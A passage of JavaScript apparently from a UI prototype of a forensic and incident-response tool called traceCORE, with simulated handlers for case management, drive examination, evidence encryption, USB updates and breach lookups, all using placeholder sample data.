    var n = 7 + this.state.versions.length - 3;
    var stamp = 'Nov 23, 9:' + (40 + this.state.versions.length - 3) + ' PM';
    var v = final
      ? { v: 'v' + n, tag: 'FINAL', text: kept + ' rows · printed by Edge', when: stamp, zone: this.state.pubZone }
      : { v: 'v' + n, tag: 'DRAFT', text: kept + ' rows · ' + pending + ' not yet reviewed', when: stamp, zone: this.state.pubZone };
    this.setState({ versions: [v].concat(this.state.versions), toast: 'Version ' + n + ' published to Cases\\Example Bank ACH Matter\\published\\v' + n + '_20261123.' });
  }

  // ----- incident trace
  fStagesList() {
    var on = this.state.fChecks; var kitAny = F_CHECKS.some(function (c) { return c.kit && on[c.id]; });
    return F_STAGES.filter(function (st) { return st.always || (st.kit && kitAny) || (st.id && on[st.id]) || (st.any && st.any.some(function (i) { return on[i]; })); });
  }
  fValidate(step) {
    var s = this.state;
    if (step === 0) {
      if (!s.fCase.trim()) { return 'Enter a case or reference number.'; }
      if (s.fBank.trim() && !/\.csv$/i.test(s.fBank.trim())) { return 'The bank login log file was not found. Fix the path or clear the box.'; }
      if (s.fStm.trim() && !/\.csv$/i.test(s.fStm.trim())) { return 'The statements file was not found. Fix the path, clear the box, or use "Open / edit statements" to create it.'; }
      if (!Object.keys(s.fUsers).some(function (u) { return s.fUsers[u]; })) { return 'Tick at least one Windows user.'; }
    }
    if (step === 1 && !(s.fTo >= s.fFrom)) { return 'INVALID - the through date is before the start date.'; }
    if (step === 2 && (s.fChecks.Defender || s.fChecks.Yara) && !s.fScanFolder.trim()) { return 'Choose an existing scan folder for the current scans, or untick them.'; }
    return '';
  }
  fRunPreflight() {
    var self = this;
    this.setState({ fPre: 'running' });
    setTimeout(function () { self.setState({ fPre: 'done' }); }, 900);
  }
  fStartRun() {
    var self = this;
    this.setState({ fStep: 4, fMax: 4, fPct: 0, fMsg: '', toast: '' });
    this.tick('fraud', 160, function () {
      var p = Math.min(100, self.state.fPct + 1);
      self.setState({ fPct: p });
      if (p >= 100) { if (self.state.fOpenPdf) { self.say('Finished. In the real tool the master PDF opens now.'); } return false; }
      return true;
    });
  }

  // ----- offline
  oStart() {
    var s = this.state; var d = O_DRIVES.filter(function (x) { return x.id === s.oSel; })[0];
    if (!d) { this.setState({ oMsg: 'Select a drive first.', oMsgKind: 'err' }); return; }
    if (d.tool) { this.setState({ oMsg: 'That is the tool drive. Pick the computer\'s own Windows drive.', oMsgKind: 'err' }); return; }
    if ((d.bitlocker && !s.oUnlocked[d.id]) || !d.windows) { this.setState({ oMsg: 'No Windows installation found on ' + d.letter + '. Unlock it if it is BitLocker-protected, or pick another drive.', oMsgKind: 'err' }); return; }
    if (!s.oEvid && !s.oHealth) { this.setState({ oMsg: 'Tick at least one thing to do.', oMsgKind: 'err' }); return; }
    var self = this;
    this.setState({ oStage: 'running', oProgress: 0, oMsg: '' });
    this.tick('offline', 150, function () {
      var p = Math.min(100, self.state.oProgress + 2);
      if (p >= 100) { self.setState({ oProgress: 100, oStage: 'done' }); return false; }
      self.setState({ oProgress: p }); return true;
    });
  }
  oUnlock() {
    var s = this.state; var v = s.oSecret.trim();
    var ok = s.oByKey ? /^\d{6}(-\d{6}){7}$/.test(v) : v.length >= 8;
    if (!v) { this.setState({ oUnlockErr: s.oByKey ? 'Type the 48-digit recovery key.' : 'Type the BitLocker password.' }); return; }
    if (!ok) { this.setState({ oUnlockErr: 'Not unlocked (code 0x80310027). Check the key or password and try again.', oSecret: '' }); return; }
    var u = copy(s.oUnlocked); u[s.oSel] = true;
    this.setState({ oUnlocked: u, oUnlockOpen: false, oSecret: '', oUnlockErr: '', oShow: false, toast: s.oSel + ': unlocked. The key was not saved or logged.' });
  }

  // ----- email check
  eOpen(id, pasted) {
    var self = this;
    var ck = copy(this.state.eChecked); ck[pasted ? 'pasted' : id] = true;
    this.setState({ screen: 'email', eStage: 'checking', eSel: id, ePasted2: !!pasted, ePct: 0, eWhy: {}, eUpdating: false, eTab: 'checks', eRowSel: '', eChecked: ck, toast: '' });
    this.tick('email', 60, function () {
      var p = Math.min(100, self.state.ePct + 4);
      self.setState(p >= 100 ? { ePct: 100, eStage: 'report' } : { ePct: p });
      return p < 100;
    });
  }
  eUpdate() {
    var self = this; var id = this.state.eSel;
    this.setState({ eUpdating: true, eUpdPct: 0 });
    this.tick('emailOnline', 70, function () {
      var p = Math.min(100, self.state.eUpdPct + 5);
      if (p >= 100) { var u = copy(self.state.eUpdated); u[self.state.ePasted2 ? 'pasted' : id] = true; self.setState({ eUpdating: false, eUpdPct: 100, eUpdated: u, toast: 'Online checks added. Each result shows when it was looked up.' }); return false; }
      self.setState({ eUpdPct: p }); return true;
    });
  }

  // ----- clients › matters › cases (prototype behaviour on CM_CLIENTS; the app overrides these with the engine)
  cmUsesOf(k) { return this.state.cmUses[k.id] || k.uses; }
  cmInOf(k) { return !!this.state.cmIn[k.id]; }
  cmToggleIn(m, k) { var o = copy(this.state.cmIn); o[k.id] = !o[k.id]; this.setState({ cmIn: o }); }
  cmToggleUse(m, k, code) { var u = this.cmUsesOf(k).slice(); var at = u.indexOf(code); if (at >= 0) { u.splice(at, 1); } else { u.push(code); } var o = copy(this.state.cmUses); o[k.id] = u; this.setState({ cmUses: o }); }
  cmOpenCase(m, k) { this.setState({ cmOpen: k.id, toast: 'Case open: ' + k.name + '. New runs and email checks go into this case only.' }); }
  cmCloseCase() { this.setState({ cmOpen: '', toast: 'Case closed. New runs and email checks are not linked to any case until you open one.' }); }
  cmImport(m) { this.setState({ miOn: true, miMatter: m, miKind: 'Payment', miFile: '', miBy: '', miWhen: '', miZone: 'Case', miErr: '', miResult: null }); }
  cmMatterTimeline(m) { this.go('case', { caseTab: 'review' }); }
  cmCreate(kind) { this.setState({ cmNew: '', toast: (kind === 'client' ? 'Client' : kind === 'matter' ? 'Matter' : 'Case') + ' created (prototype).' }); }
  cmEditAuth(m, k) {
    if (k) { var c = k.consent || {}; this.setState({ cmNew: 'consent', cmErr: '', cmReason: '', knCustodian: c.custodian || '', knOwner: c.owner || '', knConsent: c.basis || '', knConsentNote: c.note || '' }); return; }
    var a = (m && m.auth) || {}; this.setState({ cmNew: 'auth', cmErr: '', cmReason: '', mnAuthBy: a.by || '', mnAuthRole: a.role || '', mnAuthHow: a.how || '', mnAuthDate: a.dateIso || '', mnScope: a.scope || '', mnNotScope: a.notScope || '', mnAuthDoc: a.doc || '' });
  }
  raOpen(m, k) { this.go('remote', { raSel: 'sc2', raRec: '' }); }
  tlOpen(m, k) { this.go('timeline', { tlSel: 't7', tlPage: 1 }); }
  // ----- exposure (7.5 G2). The prototype shows sample results; the app calls traceCORE.
  lkCancel() { this.setState({ lkPrompt: null, lkReason: '' }); }
  pfOpenFor(m, k, p) { var inv = k && k.raw && k.raw.Investigation; this.setState({ pfOpen: { m: m ? m.id : '', k: k ? k.caseId : '', name: k ? k.name : 'this case', had: !!inv }, pfReason: '', pfErr: '', ivProfile: inv ? inv.Profile : (p && p.Suggested) || '', ivQs: inv ? [].concat(inv.Questions) : [], ivTarget: inv ? inv.Target : (p && p.DefaultTarget) || 'windows', ivFrom: inv ? inv.From : '', ivTo: inv ? inv.To : '', ivBrowser: !!(inv && inv.Sensitive && inv.Sensitive.Browser), ivMsgs: !!(inv && inv.Sensitive && inv.Sensitive.Messages) }); }
  pfSave() { this.setState({ pfOpen: null }); this.say('Profile saved (prototype).'); }
  cpCollect(p) { this.say('Prototype: Collect from this computer would open with the case\'s profile.'); }
  ldOpen(m, back) { this.setState({ ldOn: true, ldBack: back, ldMatter: m ? m.id : '', ldData: { Built: true, Leads: [] }, ldLead: null, ldSel: '' }); }
  ldLoad() {}
  ldPick(id) { this.setState({ ldSel: id }); }
  ldTimeline() { this.say('Prototype: the timeline would open filtered to these records.'); }
  lfAsk() { this.setState({ lfOn: true, lfCase: '', lfText: '', lfErr: '' }); }
  lfRun() { this.setState({ lfOn: false }); this.say('Prototype: the finding would be made.'); }
  mkFind(q) { this.setState({ mkSearch: q }); }
  mkRun() { this.setState({ mkOn: false }); }
  miPick() { this.setState({ miFile: 'wire-confirmation-1103.pdf' }); }
  miRun() { this.setState({ miResult: { Input: { Code: 'P01', Found: 'Prototype: found 2 payments with references.', Notes: [] } } }); }
  crUnlock(mode) { this.setState({ lkPrompt: null, ulPass: '' }); this.say('Prototype: the case would be decrypted and opened' + (mode === 'readonly' ? ' read-only.' : '.')); }
  crExpand(rel) { this.say('Prototype: ' + rel + ' would be decrypted now.'); }
  ecAsk(m, k) { this.setState({ ecPlan: { Name: k ? k.name : 'this case', Files: 1046, Bytes: 9.8e9, Largest: 8e9, NeedBytes: 16.1e9, FreeBytes: 142e9, Enough: true }, ecErr: '' }); }
  ecRun() { this.setState({ ecPlan: null }); this.say('Prototype: the case would be encrypted.'); }
  crSetupRun() { this.setState({ crKey: 'AGE-SECRET-KEY-1QX7Z4N9EXAMPLEEXAMPLEEXAMPLEEXAMPLEEXAMPLEEXAMPLEEXAMPLE8KD2R6WYQ', crPass: '', crPass2: '' }); }
  crFinishRun() { this.setState({ crKey: '', crStored: false, crLast6: '', appCrypt: { On: true, Confirmed: '2026-11-30 18:40' } }); this.say('Case encryption is on (prototype).'); }
  crPrint() { var st = document.getElementById('tcPrintCss'); if (!st) { st = document.createElement('style'); st.id = 'tcPrintCss'; st.textContent = '@media print { body * { visibility: hidden !important; } #tcRecPrint, #tcRecPrint * { visibility: visible !important; } #tcRecPrint { position: fixed; left: 0; top: 0; right: 0; font-size: 18px !important; } }'; document.head.appendChild(st); } try { window.print(); } catch (x) {} }
  crSaveKey() { this.say('Prototype: you would choose a folder on another drive.'); }
  crCopyKey() { this.say('Recovery key copied.'); }
  crRecoverRun() { this.say('Prototype: the case would be decrypted into a folder you choose.'); }
  lkOpen(mode) { var p = this.state.lkPrompt || {}; this.setState({ lkPrompt: null, lkReason: '' }); this.say(mode === 'readonly' ? (p.Name || 'Case') + ' opened read-only.' : 'Case taken over and checked. Logged in the custody log.'); }
  cmChkDismiss() { this.setState({ cmChkShow: false }); }
  drvLoad(again) { if (again) { this.say('Looked again: ' + (DRV_SAMPLE.Targets.length) + ' USB drives.'); } this.setState({ drvSetup: DRV_SAMPLE }); }
  drvFrom(k) { this.setState({ dcFrom: k, dcPlan: null }); this.drvReplan(); }
  drvChooseZip() { var d = Object.assign({}, this.state.drvSetup || DRV_SAMPLE); d.Zip = { Version: '7.5.1', Edition: 'Internal', KeyId: 'elemental-2026', Platforms: d.Platforms }; this.setState({ drvSetup: d, dcFrom: 'zip', dcPlan: null }); this.drvReplan(); }
  drvPick(m) { this.setState({ dcMount: m, dcPlan: null }); this.drvReplan(m); }
  drvReplan(m) { var mount = m || this.state.dcMount; if (!mount) { return; } var self = this; setTimeout(function () { var fat = /G:/.test(mount); self.setState({ dcPlan: { Mount: mount, Ok: true, Problems: [], Warnings: fat ? ['FAT32 cannot hold files over 4 GB, so large evidence (disk images, memory) would not fit; fine for the program and small cases.'] : [], Action: fat ? 'new' : 'update', From: fat ? '' : '7.4.2', To: '7.5.0', Needed: '3.1 GB', Free: fat ? '58 GB' : '212 GB',
    Kept: fat ? [] : ['Cases (3)', 'Reports', 'case\\ files', 'settings.json', 'saved keys and sign-ins (encrypted)'], KeepVersion: fat ? '' : '7.4.2', Identity: { Model: fat ? 'Kingston DataTraveler' : 'SanDisk Extreme', Serial: fat ? 'EXAMPLE7781' : 'EXAMPLE0004F2A', Label: fat ? 'KINGSTON' : 'TRACECORE' } } }); }, 120); }
  drvCopy() { var self = this, steps = [['Checked what\'s being copied', '7.5.0 Internal manifest signature valid (Elemental Enterprise release key) · 4,812 files'], ['Copied to a holding folder on F:', 'traceCORE\\.staging · 3.1 GB · 2 min 41 s'], ['Read every file back from F: and compared SHA-256', '4,812 of 4,812 match · flushed to the drive'], ['Switched F: to 7.5.0', '7.4.2 moved to traceCORE\\versions\\7.4.2'], ['Checked what must not change', 'Cases 41 files · Reports 214 · case\\ 9 · settings and keys: unchanged (names, sizes and times before and after; settings and keys by SHA-256)']];
    var pct = 0; this.setState({ drvJob: { kind: 'copy', label: 'SANDISK EXTREME', prog: { Pct: 0, Text: 'Checking what is being copied', Steps: [], Done: false } } });
    this.tick('drv', 90, function () { pct += 4; var n = Math.min(5, Math.floor(pct / 20)); var done = pct >= 100;
      self.setState({ drvJob: { kind: 'copy', label: 'SANDISK EXTREME', prog: { Pct: Math.min(100, pct), Text: done ? 'Done' : (pct < 85 ? 'Copying ' + (pct * 0.031).toFixed(1) + ' GB of 3.1 GB' : 'Reading every file back from the drive'), Done: done, Steps: steps.slice(0, n).map(function (x) { return { Name: x[0], Detail: x[1] }; }), Result: done ? { Ok: true, Mount: 'F:\\', Version: '7.5.0', Edition: 'Internal' } : null } } }); return !done; }); }
  drvStop() { this.stop('drv'); this.setState({ drvJob: { kind: (this.state.drvJob || {}).kind || 'copy', prog: { Done: true, Error: 'Stopped. The drive still starts the version it had; the next copy reuses what was already copied and checked.', Steps: [], Pct: 0 } } }); }
  drvEject() { this.say('F: can be unplugged.'); }
  drvGoBack(folder, ver) { var d = Object.assign({}, this.state.drvSetup || DRV_SAMPLE); d.Pending = { To: ver }; this.setState({ drvSetup: d }); this.say('Close traceCORE to finish. It switches to ' + ver + ' as soon as it closes, then opens again. Cases, reports and settings stay as they are.'); }
  drvCancelBack() { var d = Object.assign({}, this.state.drvSetup || DRV_SAMPLE); d.Pending = null; this.setState({ drvSetup: d }); }
  drvTidy(folders) { var d = Object.assign({}, this.state.drvSetup || DRV_SAMPLE); d.Versions = d.Versions.filter(function (v) { return folders.indexOf(v.Folder) < 0; }); this.setState({ drvSetup: d }); this.say('Removed ' + folders.length + ' older version' + (folders.length === 1 ? '' : 's') + '.'); }
  drvPrepare(id) { var self = this, pct = 0; this.setState({ drvJob: { kind: 'prepare', label: 'TRACECORE', prog: { Pct: 1, Text: 'Erasing and setting up the drive (approve the system prompt)', Steps: [], Done: false } } });
    this.tick('drv', 90, function () { pct += 5; var done = pct >= 100; self.setState({ drvJob: { kind: 'prepare', label: 'TRACECORE', prog: { Pct: Math.min(100, pct), Text: pct < 25 ? 'Erasing and setting up the drive' : 'Copying', Done: done, Steps: done ? [{ Name: 'Checked what\'s being copied', Detail: 'this drive, 7.5.0 Internal · 4,812 files' }, { Name: 'Copied to a holding folder on H:', Detail: '3.1 GB' }, { Name: 'Read every file back from H: and compared SHA-256', Detail: '4,812 of 4,812 match' }, { Name: 'Switched H: to 7.5.0', Detail: 'new traceCORE drive' }, { Name: 'Checked what must not change', Detail: 'nothing there before' }] : [], Result: done ? { Ok: true, Mount: 'H:\\', Version: '7.5.0', Edition: 'Internal' } : null } } }); return !done; }); }
  xpOpen(m, k) { this.go('exposure', { xpData: XP_SAMPLE, xpDomain: 'northwind.example', xpCveText: 'CVE-2099-0001, CVE-2099-0003', xpValue: 'sam@northwind.example', xpFails: [] }); }
  xpRun(cmd, a) { this.setState({ toast: 'Done (prototype).' }); }
  xpDoAllow(a) { var d = Object.assign({}, this.state.xpData || XP_SAMPLE); d.Policy = { AllowOnline: !!a.Allow, Providers: a.Providers, By: 'tech1', WhenUtc: '2026-11-29 21:15:00 UTC', Reason: a.Reason }; this.setState({ xpData: d, xpAllow: null }); }
  xpDoPreview(p, v) { this.setState({ xpPrev: { Provider: p, Sends: v, To: 'haveibeenpwned.com (Australia)', What: 'one email address', Key: 'your Have I Been Pwned key, in the request header (never stored with the result)', NotSent: 'no passwords, files, names or other case data', Kept: 'the breaches returned, the time and a fingerprint of the answer, in this case only' } }); }
  xpDoLookup() { this.setState({ xpPrev: null, toast: 'Looked up and saved in the case (prototype).' }); }
  xpDoFinding(r) { this.setState({ toast: 'Finding written as a hypothesis, citing the saved result (prototype).' }); }
  xpOpenFile(r) { this.setState({ toast: 'The saved result opens (prototype).' }); }
  // ----- collect from this computer (7.5 F2). The prototype shows sample states; the app calls traceCORE.
  clLoad() { this.setState({ clView: 'setup', clSetup: CL_SAMPLE.setup }); }
  clStartRun() { this.setState({ clView: 'running', clStatus: CL_SAMPLE.status }); }
  clStopRun() { this.setState({ clView: 'done', clResult: CL_SAMPLE.result }); }
  clAgainRun() { this.setState({ clView: 'setup', clResult: null, clStatus: null }); }
  clPrivacy() { this.setState({ toast: 'System Settings opens at Full Disk Access (prototype).' }); }
  clFolder() { this.setState({ toast: 'The package folder opens (prototype).' }); }
  // ----- exchange packages (7.5 C2). The prototype shows real verifier output for the made-up Northwind package; the app calls traceCORE.
  exPick(kind) { this.setState({ exRes: kind === 'zip' ? EX_SAMPLE.bad : EX_SAMPLE.ok, exErr: '' }); }
  exVerifyPath(p) { this.go('verify', { exRes: EX_SAMPLE.ok, exErr: '' }); }
  exSave() { this.setState({ toast: 'Report saved beside the package (prototype).' }); }
  exAddFromVerify() { this.setState({ exDlg: { mode: 'add', res: this.state.exRes, caseName: this.state.exRes.OpenCase } }); }
  exAddPick(k) { this.setState({ exDlg: { mode: 'add', res: EX_SAMPLE.ok, caseName: k ? k.name : 'this case' } }); }
  exAddConfirm() { this.setState({ exDlg: null, toast: 'Package added and checked again in the case (prototype).' }); }
  exExportOpen(r, k) { this.setState({ exDlg: { mode: 'export', runName: r[0] + ' · ' + r[1], run: r[3], out: 'E:\\Exports', zip: true, size: '212 files · 48.3 MB' } }); }
  exPickOut() { this.setState({ exDlg: Object.assign({}, this.state.exDlg, { out: 'E:\\Exports' }) }); }
  exExportGo() { this.setState({ exDlg: null, toast: 'Package written with its zip, and the export is in the custody log (prototype).' }); }
  cvOpen(m, k) { this.go('coverage', { cvSel: 'src:Security' }); }
  cxOpen(m, k) { this.go('compromise', { cxSel: 'e1' }); }
  imOpen(m, k) { this.go('import', { imSel: 'f1' }); }
  m3Open(m, k) { this.go('m365', { m3Sel: 'signins' }); }
  m3SignIn() { var self = this; this.setState({ m3Step: 'code' }); setTimeout(function () { if (self.state.m3Step === 'code') { self.setState({ m3Step: 'in', toast: 'Signed in as it-admin@northwind.example.' }); } }, 2500); }
  m3SignOut() { this.setState({ m3Step: 'out', toast: 'Signed out: the sign-in was forgotten.' }); }
  m3Run(list) { this.setState({ toast: 'Collecting ' + list.length + ' items from Microsoft 365 (the audit log search can take several minutes)…' }); }
  imPick(kind) { this.setState({ toast: 'Choose a ' + kind + ' (the app opens the Windows picker here).' }); }
  imImport(list) { this.setState({ toast: 'Imported ' + list.length + ' files into the case: copied, made read-only and fingerprinted; recorded in the custody log. The timeline was rebuilt.' }); }
  cxJump(kind) { this.go(kind === 'persist' ? 'persist' : kind === 'remote' ? 'remote' : kind === 'coverage' ? 'coverage' : kind === 'm365' ? 'm365' : 'timeline'); }
  cxRecheck() { this.setState({ toast: 'Checked again from the records in the case: same answers.' }); }
  cxMakeFindings() { this.setState({ toast: '3 findings made as hypotheses, one per question, each linked to its evidence. Review them in Findings.' }); }
  cxToggle(id, title, on) { var o = copy(this.state.cxDone); if (on) { o[id] = 'now · ' + this.state.examiner; } else { delete o[id]; } this.setState({ cxDone: o }); }
  ghBegin() { this.setState({ ghState: 'wait' }); }
  ghOpenPage() { var self = this; this.say(OTHER_NOTE + 'github.com/login/device in the browser. Enter the code there and approve "traceCORE Internal".'); setTimeout(function () { if (self.state.ghState === 'wait') { self.setState({ ghState: 'on', toast: 'Signed in as jmorgan895. This drive can now read jmorgan895/tracecore-internal; the sign-in is saved encrypted on the drive.' }); } }, 2500); }
  ghCancelFlow() { this.setState({ ghState: 'off' }); }
  ghDisconnectDrive() { this.setState({ ghState: 'off', toast: 'This drive is disconnected and its saved sign-in was erased. To cut it off from another computer, revoke "traceCORE Internal" at github.com › Settings › Applications.' }); }
  ghFetchPack() { this.say('Elemental IT pack downloaded and checked (prototype).'); }
  tlFilter(o) { this.setState(o); }
  tlZoom(b) { this.say('Zooms the list to that hour (prototype).'); }
  tlPageBy(d) { this.say((d < 0 ? 'Earlier' : 'Later') + ' page (prototype).'); }
  tlSetPin(id, on) { var p = Object.assign({}, this.state.tlPins); if (on) { p[id] = true; } else { delete p[id]; } this.setState({ tlPins: p }); }
  tlSetTags(id, tags) { var m = Object.assign({}, this.state.tlTagMap || {}); m[id] = tags; this.setState({ tlTagMap: m }); }
  tlTypeNote(id, v) { var n = Object.assign({}, this.state.tlNotes); n[id] = v; this.setState({ tlNotes: n }); }
  tlSaveNote(id, v) {}
  tlMakeFinding(r) { this.say('Opens a new finding with this record linked (prototype).'); }
  tlExport() { this.say('Writes the evidence pack: timeline CSV and PDF, pinned records with notes, source file hashes and the custody log, sealed with a SHA-256 list (prototype).'); }
  peOpen(m, k) { this.go('persist', { peCat: 'review', peSel: '', peRec: '', peFilter: 'all' }); }
  peMakeFinding(it) { this.say('Opens a new finding with this item and its record linked (prototype).'); }
  raMakeFinding(t, inWin) { this.say('Opens a new finding with this tool\'s sessions and sources already linked as supporting records (prototype).'); }
  itSave() { this.go('settings', { setTab: 'itp', toast: 'Profile saved on this drive (prototype).' }); }
  itDetectRun() { }
  itSkip() { this.go('home'); }
  itCatUpdate() { this.say('Catalog is up to date (prototype). Public catalog and Elemental additions update with the other definitions.'); }
  itStartWizard(p, step) { this.go('itwiz', { itStep: step, itEditId: p && p.source !== 'elemental' ? p.id : '', itVals: {}, itFoundOff: {} }); }
  itMakeDefault(p) { this.setState({ toast: p.name + ' is now the default for new clients (prototype).' }); }
  itExport(p) { this.setState({ toast: 'Saved Reports\\_it-profiles\\' + p.id + '.json. Send it to add it to the Elemental pack in the private repository (prototype).' }); }
  itAssign(c, ids) { this.setState({ cmItEditing: false, toast: 'IT profiles saved for ' + (c ? c.name : 'the client') + ' (prototype).' }); }
  fdOpen(m, k) { this.go('findings', { fdSel: '', fdRec: '', fdFilter: 'all', fdEdit: '', fdPick: '', fdReviewing: false }); }
  fdSave(f) { var s = this.state; if (s.fdEdit === 'status') { var x = Object.assign({}, s.fdStatusX); x[f.id] = s.fdEditStatus; this.setState({ fdStatusX: x }); } this.setState({ fdEdit: '', toast: 'Saved as a new version and written to the custody log (prototype).' }); }
  fdSaveReview(f) { this.setState({ fdReviewing: false, toast: 'Review signed (prototype).' }); }
  fdStartPick(side) { var r = FD_RECS; this.setState({ fdPick: side, fdSearch: '', fdEdit: '', fdReviewing: false, fdCands: Object.keys(r).map(function (k) { return { ref: k, kind: 'Timeline', when: r[k].when, source: r[k].source, what: r[k].what }; }) }); }
  fdSearchRecords(q) { }
  fdLink(f, side, c) { this.setState({ fdPick: '', toast: 'Linked ' + c.source + ' to ' + f.no + ' as a new version (prototype).' }); }
  cmSaveAuth(m) { this.setState({ cmNew: '', toast: 'Authority saved and written to the custody log (prototype).' }); }
  cmSaveConsent(m, k) { this.setState({ cmNew: '', toast: 'Custodian and consent saved and written to the custody log (prototype).' }); }
  mnAttach(m) { this.setState({ mnAuthDoc: 'Engagement-letter-signed.pdf · 184 KB · SHA-256 3f1a…c9e2' }); }
  cmAssign(m, cid) { this.say('Matter assigned (prototype).'); }
  cmLegacy() { return []; }
  cmLink(m, k, p) {}
  cmOpenRun(r) { this.say(OTHER_NOTE + 'the run folder in File Explorer.'); }
  cmThisComputer() { return 'WORKSTATION-01'; }
  eAddToCase(x) { this.setState({ eQuick: false, toast: 'Added to ' + x.k.name + ', marked "added later from a Quick check" with fingerprints.' }); }

  // ----- drive passphrase for online-lookup keys (prototype; the app calls the engine)
  kpCreate() { var s = this.state; if ((s.kpPass || '').length < 12) { this.setState({ kpErr: 'Use 12 characters or more (a short sentence works well).' }); return; } if (s.kpPass !== s.kpPass2) { this.setState({ kpErr: 'The two passphrases are different.' }); return; } this.setState({ kpExists: true, kpUnlocked: true, kpPass: '', kpPass2: '', kpErr: '', toast: 'Passphrase set. Add your keys now.' }); }
  kpUnlock() { if ((this.state.kpPass || '').length < 12) { this.setState({ kpErr: 'Wrong passphrase.' }); return; } this.setState({ kpUnlocked: true, kpPass: '', kpErr: '', toast: 'Keys unlocked until traceCORE closes.' }); }

  // ----- settings
  setLinked(id, val, extra) { var l = copy(this.state.linked); l[id] = val; var st = { linked: l }; if (extra) { for (var k in extra) { st[k] = extra[k]; } } this.setState(st); }
  startDownload() {
    var self = this; var id = this.state.comp;
    this.setState({ dl: 0, dlFor: id });
    this.tick('dl', 120, function () {
      var d = self.state.dl + 5;
      if (d >= 100) { var c = COMPONENTS.filter(function (x) { return x.id === id; })[0]; self.setLinked(id, true, { dl: -1, dlFor: '', toast: c.name + ' linked. ' + (id === 'libpff' || id === 'bulk_extractor' ? 'The fingerprint matches the maker\'s release.' : (id === 'velociraptor' ? 'Signed by Rapid7 LLC.' : 'All 8 programs are signed by Microsoft Corporation.')) }); return false; }
      self.setState({ dl: d }); return true;
    });
  }

  renderVals() {
    var self = this; var s = this.state;
    var internal = (this.props.edition ?? 'Internal') === 'Internal';
    var sysReady = internal || s.linked.sysinternals;
    function set(key) { return function (e) { var o = {}; o[key] = e.target.value; self.setState(o); }; }
    function flip(key) { return function () { var o = {}; o[key] = !self.state[key]; self.setState(o); }; }

    // ===== navigation
    var capOff = function (k) { return self.capOff ? self.capOff(k) : null; };
    var caps = s.appCaps || null; var capOs = caps && caps.Os !== 'windows' ? caps : null;
    function navItem(label, icon, key) {
      var off = !!capOff(key);
      if (off) {
        var sel = s.screen === 'unavail' && s.unKey === key;
        return { label: label, icon: ICONS[icon], off: true, style: 'display: flex; align-items: center; gap: 12px; min-height: 44px; padding: 0 12px; border-radius: 999px; border: 0; text-align: left; width: 100%; color: #8e8e93; ' + (sel ? 'background: #e5e5ea;' : 'background: transparent;'), go: function () { self.go(key); } };
      }
      var on = s.screen === key || (key === 'cases' && (s.screen === 'findings' || s.screen === 'remote' || s.screen === 'persist' || s.screen === 'timeline' || s.screen === 'coverage' || s.screen === 'compromise' || s.screen === 'import' || s.screen === 'm365'));
      return {
        label: label, icon: ICONS[icon],
        style: 'display: flex; align-items: center; gap: 12px; min-height: 44px; padding: 0 12px; border-radius: 999px; border: 0; text-align: left; width: 100%; ' + (on ? 'background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'background: transparent; color: #000000;'),
        go: function () { self.go(key); }
      };
    }
    var unU = s.screen === 'unavail' ? capOff(s.unKey) : null;
    var capList = capOs && capOs.Unavailable ? (Array.isArray(capOs.Unavailable) ? capOs.Unavailable : [capOs.Unavailable]) : [];
    var capN = ['No tools', 'One tool', 'Two tools', 'Three tools', 'Four tools', 'Five tools'][capList.length] || (capList.length + ' tools');
    var capSys = capOs ? capOs.OsName + (capOs.OsVersion && capOs.Os === 'macos' ? ' ' + capOs.OsVersion.replace(/ \(.*$/, '') : (capOs.OsVersion ? ' (' + capOs.OsVersion + ')' : '')) + (capOs.ArchText ? (capOs.Os === 'macos' ? ' (' + capOs.ArchText + ')' : ', ' + capOs.ArchText) : '') : '';
    var navMain = [
      navItem('Home', 'home', 'home'), navItem('Cases', 'cases', 'cases'), navItem('IT health check', 'health', 'health'), navItem('Usage timeline', 'usage', 'usage'),
      navItem('Evidence timeline', 'evidence', 'evidence'), navItem('Case timeline', 'caseT', 'case')].concat(capOs && capOs.Collect ? [navItem('Collect from this computer', 'collect', 'collect')] : []).concat([navItem('Incident trace', 'fraud', 'fraud'),
      navItem('Offline examination', 'offline', 'offline'), navItem('Email check', 'email', 'email')
    ]);
    var navMore = [navItem('What it checks', 'checks', 'checks'), navItem('Artifact library', 'library', 'library'), navItem('Verify evidence', 'verify', 'verify'), navItem('Reports', 'reports', 'reports'), navItem('Updates', 'upd', 'upd'), navItem('Diagnostics', 'diag', 'diag'), navItem('Settings', 'settings', 'settings')];
    var titles = {
      home: 'traceCORE 7.5', health: 'IT health check - traceCORE 7.5', usage: 'traceCORE 7.5 | Computer usage timeline', evidence: 'Evidence timeline - traceCORE 7.5',
      case: 'Case timeline - Example Bank ACH Matter', fraud: 'traceCORE 7.5 | Incident trace', offline: 'Offline examination - traceCORE 7.5',
      unavail: 'Not available here - traceCORE', exposure: 'Exposure - traceCORE', collect: 'Collect from this computer - traceCORE', checks: 'What this tool checks - traceCORE', library: 'Artifact library - traceCORE', verify: 'Verify evidence - traceCORE', reports: 'Reports - traceCORE', diag: 'Diagnostics - traceCORE', cases: 'Cases - traceCORE', findings: 'Findings - traceCORE', remote: 'Remote access - traceCORE', persist: 'Startup items - traceCORE', timeline: 'Timeline - traceCORE', coverage: 'Coverage - traceCORE', compromise: 'Compromise check - traceCORE', import: 'Import tool output - traceCORE', m365: 'Microsoft 365 - traceCORE', itwiz: 'IT profile - traceCORE', upd: 'Updates - traceCORE', settings: 'traceCORE - Settings', email: 'Email check - traceCORE 7.5'
    };

    // ===== home
    function tile(title, text, icon, key, isNew) {
      var u = capOff(key);
      if (u) {
        return {
          title: title, text: u.Short, icon: ICONS[icon], isNew: false, off: true, go: function () { self.go(key); },
          iconBox: 'width: 40px; height: 40px; border-radius: 10px; display: flex; align-items: center; justify-content: center; background: #ececf0;', iconColor: '#8e8e93',
          style: 'display: flex; flex-direction: column; align-items: flex-start; gap: 10px; padding: 20px; border-radius: 18px; border: 1px dashed #c6c6c8; background: #f7f7f9; color: #8e8e93; text-align: left; min-height: 168px; box-sizing: border-box;'
        };
      }
      return {
        title: title, text: text, icon: ICONS[icon], isNew: !!isNew, off: false, go: function () { self.go(key); },
        iconBox: 'width: 40px; height: 40px; border-radius: 10px; display: flex; align-items: center; justify-content: center; background: ' + (isNew ? '#0a6cdb' : '#e3e3e8') + ';',
        iconColor: isNew ? '#ffffff' : '#0a6cdb',
        style: 'display: flex; flex-direction: column; align-items: flex-start; gap: 10px; padding: 20px; border-radius: 18px; border: 0; background: #ffffff; text-align: left; min-height: 168px; box-sizing: border-box;' + (isNew ? ' box-shadow: inset 0 0 0 2px #0a6cdb;' : '')
      };
    }
    var tiles = [
